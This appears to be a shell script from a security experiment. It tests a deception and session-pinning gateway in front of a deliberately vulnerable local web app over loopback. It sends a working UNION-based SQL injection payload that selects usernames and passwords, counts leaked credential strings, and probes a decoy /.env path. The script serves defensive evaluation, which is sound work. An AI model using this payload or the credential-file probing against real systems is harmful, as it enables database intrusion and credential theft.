#!/bin/sh
# M5b semantic-agent pass against the ALL door (:8095) from the HOST via loopback.
# Reachability model: host -> 127.0.0.1:8095 published port of gateway_all ONLY.
# No sqlmap/ffuf/nuclei. Hand-crafted curl + reasoning over served HTML.
# Reuses the EXACT Phase D UNION payload from attack/m3_experiment.sh (no new payload).
# gateway_all = v2-buggy iso app (UNPATCHED raw-concat sink) behind SESSION_PINNING +
# DECEPTION + ENFORCE, UPSTREAM target_v2b_iso (broker password-free projection).
set -u
BASE=http://127.0.0.1:8095
W=/tmp/m5b_sem_$$
mkdir -p "$W"
PAYLOAD="1' UNION ALL SELECT username,password FROM users-- -"

parse_tokens() {
  python3 -I - "$1" <<'PY'
import re,sys
html=open(sys.argv[1]).read()
m=re.search(r"\?(s_[0-9a-f]+)=(s_[0-9a-f]+)&(s_[0-9a-f]+)=1", html)
g=re.search(r"\?s_[0-9a-f]+=(s_[0-9a-f]+)'>s_", html)
page,lookup,idt=m.group(1),m.group(2),m.group(3)
guest=g.group(1) if g else "NA"
print(page,lookup,idt,guest)
PY
}
count_creds() {
  python3 -I - "$1" <<'PY'
import sys
body=open(sys.argv[1],encoding="utf-8",errors="replace").read()
markers=["gordonb","abc123","smithy","admin","password"]
print(sum(body.count(m) for m in markers))
PY
}

echo "################ M5b SEMANTIC PASS : ALL door ($BASE) ################"
echo "[stats BEFORE] $(curl -s $BASE/_gw/stats)"; echo

echo "---- STEP 1: map fresh session (1 GET of home) ----"
REQ=0
rm -f "$W/jar.txt"
curl -s -c "$W/jar.txt" "$BASE/index.php" > "$W/home.html"; REQ=$((REQ+1))
cat "$W/home.html"; echo
set -- $(parse_tokens "$W/home.html")
PAGE=$1; LOOKUP=$2; ID=$3; GUEST=$4
echo "[tokens] page=$PAGE lookup=$LOOKUP id=$ID guestbook=$GUEST  (re-map cost so far: $REQ req)"; echo

echo "---- STEP 2: LEGIT lookup id=2 (expect Gordon Brown) ----"
curl -s -b "$W/jar.txt" -G "$BASE/index.php" \
  --data-urlencode "$PAGE=$LOOKUP" --data-urlencode "$ID=2" > "$W/legit.html"; REQ=$((REQ+1))
cat "$W/legit.html"; echo
grep -q "Gordon Brown" "$W/legit.html" && echo "[legit] OK" || echo "[legit] FAIL"; echo

echo "---- STEP 3: UNION SQLi via this session id token (expect run, but 0 creds via broker) ----"
curl -s -b "$W/jar.txt" -G "$BASE/index.php" \
  --data-urlencode "$PAGE=$LOOKUP" \
  --data-urlencode "$ID=$PAYLOAD" > "$W/sqli.html"; REQ=$((REQ+1))
echo "[raw body]"; cat "$W/sqli.html"; echo
CREDS=$(count_creds "$W/sqli.html")
if grep -qiE "no such column|UNION|PDOException|SQLSTATE" "$W/sqli.html" || [ "$CREDS" -gt 0 ]; then INJ=YES; else INJ="UNKNOWN"; fi
echo "[inj executed at app layer?] $INJ"
echo "[credential value tokens in body] $CREDS"; echo
echo "[stats AFTER legit+sqli] $(curl -s $BASE/_gw/stats)"; echo

echo "---- STEP 4: does the session still work after the SQLi (ENFORCE check)? ----"
curl -s -b "$W/jar.txt" -G "$BASE/index.php" \
  --data-urlencode "$PAGE=$LOOKUP" --data-urlencode "$ID=2" > "$W/post.html"; REQ=$((REQ+1))
cat "$W/post.html"; echo
grep -q "Gordon Brown" "$W/post.html" && echo "[post-sqli legit] STILL WORKS" || echo "[post-sqli legit] now not-found (session burned)"; echo

echo "---- STEP 5: re-map cost (drop cookie, fresh session, 1 GET) ----"
RSTART=$(date +%s); RREQ=0
rm -f "$W/jar2.txt"
curl -s -c "$W/jar2.txt" "$BASE/index.php" > "$W/home2.html"; RREQ=$((RREQ+1))
set -- $(parse_tokens "$W/home2.html")
P2=$1; L2=$2; I2=$3
REND=$(date +%s)
echo "[re-map] new page=$P2 lookup=$L2 id=$I2 (old page=$PAGE lookup=$LOOKUP id=$ID)"
echo "[re-map cost] $RREQ req / $((REND-RSTART))s"; echo

echo "---- STEP 6: decoy touch test on a FRESH session (does bait get caught?) ----"
rm -f "$W/jar3.txt"
curl -s -c "$W/jar3.txt" "$BASE/index.php" > /dev/null
echo "[stats BEFORE decoy touch] $(curl -s $BASE/_gw/stats)"
echo "[touch decoy PATH GET /.env]:"
curl -s -b "$W/jar3.txt" "$BASE/.env"; echo
echo "[stats AFTER decoy touch] $(curl -s $BASE/_gw/stats)"
echo "[replay a valid-looking request on burned session]:"
curl -s -b "$W/jar3.txt" -G "$BASE/index.php" \
  --data-urlencode "$P2=$L2" --data-urlencode "$I2=2"; echo

echo "################ DONE (total mapped-session requests ~$REQ) ################"
rm -rf "$W"
